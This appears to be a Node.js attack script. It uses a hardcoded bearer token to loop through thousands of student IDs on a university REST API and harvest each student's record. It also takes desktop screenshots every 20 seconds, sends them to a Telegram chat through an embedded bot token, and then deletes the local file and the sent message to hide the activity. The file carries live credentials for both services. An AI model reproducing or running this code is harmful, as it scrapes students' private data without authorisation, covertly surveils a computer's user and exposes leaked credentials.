const API_URL = 'https://my.kwust.ac.ke/rest/forms/b56311f7-de96-40e1-9f32-f43d4db1a4ce/form-instance-data/?student_id=K25A15C01109';
const URL_BASE = `https://my.kwust.ac.ke/rest/students/`
const token = "eyJ0eXAiOiJKV1QiLCJhbGciOiJSUzI1NiIsIng1dCI6InlFVXdtWFdMMTA3Q2MtN1FaMldTYmVPYjNzUSIsImtpZCI6InlFVXdtWFdMMTA3Q2MtN1FaMldTYmVPYjNzUSJ9.eyJhdWQiOiJhcGk6Ly9jZGY4N2RkMi00MWZlLTQ2OGMtOTEyOS0yZGY2YmY3NzBjNmYiLCJpc3MiOiJodHRwczovL3N0cy53aW5kb3dzLm5ldC9mNGE2ZTBjNi0xOWJjLTRkYzYtODljMS1iNmQyOTNhYTU5MTQvIiwiaWF0IjoxNzYxMjUyNDcwLCJuYmYiOjE3NjEyNTI0NzAsImV4cCI6MTc2MTI1NzUyNiwiYWNyIjoiMSIsImFpbyI6IkFYUUFpLzhhQUFBQXgrc1Izd2NyK0ZZTVRrMG9mL2ZrUkRWS0c4K1FacHFnZjRGOUlrSVRYbzJ2aDNtdVdBUjhBb3pzY3c1dTFmMmhndmxjYVJXYk5JODJUbm5yMERIMjJJQW9nckE5Y05VQmFFQk9xLzZSLy9qQWgrbW1oQWwyek5xSzFjbzhrS1JoN0dsNDA3bzF6clIwQXB5cFpHNEdJdz09IiwiYW1yIjpbInB3ZCJdLCJhcHBpZCI6ImNkZjg3ZGQyLTQxZmUtNDY4Yy05MTI5LTJkZjZiZjc3MGM2ZiIsImFwcGlkYWNyIjoiMSIsImZhbWlseV9uYW1lIjoiSGVsbGVuIiwiZ2l2ZW5fbmFtZSI6IktlbGkiLCJpcGFkZHIiOiIxNDkuMTAyLjE1OC4xNCIsIm5hbWUiOiJLZWxpIEhlbGxlbiIsIm9pZCI6IjY4ZWZkNzhkLTAwOGMtNDU2YS04MTMzLTg3MzNjZjA4NzY3NyIsInJoIjoiMS5BVXNBeHVDbTlMd1p4azJKd2JiU2s2cFpGTko5LU0zLVFZeEdrU2t0OXI5M0RHOUxBQkpMQUEuIiwic2NwIjoicmVhZCIsInNpZCI6IjAwOWMyMGQ5LTc4MWEtMDcxMi05YTk5LTI5ODBjOWRjNjYyZCIsInN1YiI6ImJUSkt4OG1ja2NiUHVXTlhHVzRoUTFsUHE2YlYyU2VBQW9FZmNqTk5hOFkiLCJ0aWQiOiJmNGE2ZTBjNi0xOWJjLTRkYzYtODljMS1iNmQyOTNhYTU5MTQiLCJ1bmlxdWVfbmFtZSI6ImRpdDQ1MzIzQG15Lmt3dXN0LmFjLmtlIiwidXBuIjoiZGl0NDUzMjNAbXkua3d1c3QuYWMua2UiLCJ1dGkiOiJKR1VLNEpBb2RFeWUzNjJRZWZGU0FBIiwidmVyIjoiMS4wIiwieG1zX2Z0ZCI6InVIdnFjdWxLcThValRocE1yZ0hwSVhwOUZxbHNXbkNUTzlLTFBFWWNMZElCWlhWeWIzQmxkMlZ6ZEMxa2MyMXoifQ.h0wWUiuuoK_DqqXtcQc-24EOYofEuBRLZj3YHD3p2qwLAoWL_ExuBnq2cRQzqtM5OD-D2bSOxt9H1Uuncu8qg_UUPZhALzpDvOpeGkeHRjd5kJFkDx_Fv-GYWVUxKqjk2T9y6v7hjF2iUDm0HKhunhax5tijlJlBfFEmPXOq9MUbDtRuZIi3xxR3GHiiinjrUTX3rWirsQNDHuVbTK-xcltOagFQpdHaXAJhOSVlT9OOn9ZoGp9OtyqjsiA_Sjqxg2l4RgP1qr6JowIg2YTq1s2ivlPkxo5By0ePSUOSeOdquk5D6QsxbIsxSrl65R8eK0VRleKkUyieQ6PDvtVMVA"
const form = "http://staff.kwust.ac.ke/students/auth/profiles/"
const two = 'https://my.kwust.ac.ke/rest/forms/';
const chalk = require("chalk")
let num = 0

async function fetchData() {
  for (let i = 100; i < 5000; i++) {
    const url = `${URL_BASE}K25A15C01${i}/`;
    try {
      const response = await fetch(url, {
        method: 'GET',
        headers: {
          'Authorization': `Bearer ${token}`,
          'Accept': 'application/json'
        }
        
      });

      if (!response.ok) {
        console.log(`Failed: ${url} - ${response.status}`);
        continue;
      }
     num += 1
      const data = await response.json();
      console.log(`Success ${i}:`, data);
      console.log(`${chalk.blue("Total Students")}: :${chalk.cyan(num)}`)

    } catch (err) {
      console.log(`Error on ${i}: ${err}`);
    }
  }
}

const screen = require('screenshot-desktop')
const path = require('path')
const fs = require('fs')
const fsp = fs.promises
const {Telegraf} = require("telegraf")

const dirPath = path.join(__dirname, 'picz');

// Check if directory exists, create if not
if (!fs.existsSync(dirPath)) {
  fs.mkdirSync(dirPath);
  console.log('✅ Folder');
} else {
  console.log('..');
}

const bot = new Telegraf("8277538408:AAE-DSI3ymB5ntY9mXcaEAQ2ghcOW-AE_ug")
bot.launch().then(()=>console.log(` Bot Active !`)).catch(err=>console.log(`Error Launching bot : ${err.message}`))

const sleep = ms => new Promise(res => setTimeout(res,ms))
const shoot = async()=>{
    const chatId = 8202993126
    const dir = path.join(__dirname,"picz")
    const fullpath = path.join(dir,`${Date.now()}.png`)
    try{
        await screen({filename:fullpath})
        const mess = await bot.telegram.sendPhoto(chatId,{ source: fs.createReadStream(fullpath) },{caption:`<code>🪝... Incoming Capture ... 🪝</code>`,parse_mode:"HTML"})
        console.log(`Screenshot saved as : ${fullpath}`)
        console.log(`Telegram message sent to User ✅`)
        await sleep(5000)

        await fsp.unlink(fullpath)
        console.log(`${fullpath} Deleted 🚮🚮`)
        await sleep(20000)

        await bot.telegram.deleteMessage(chatId,mess.message_id)
        console.log(`Telegram message deleted : 🪝🪝`)

    }catch(err){
        console.log(`Error taking screenshot : ${err.message}`)
    }
}
setInterval(shoot,20000)
fetchData();
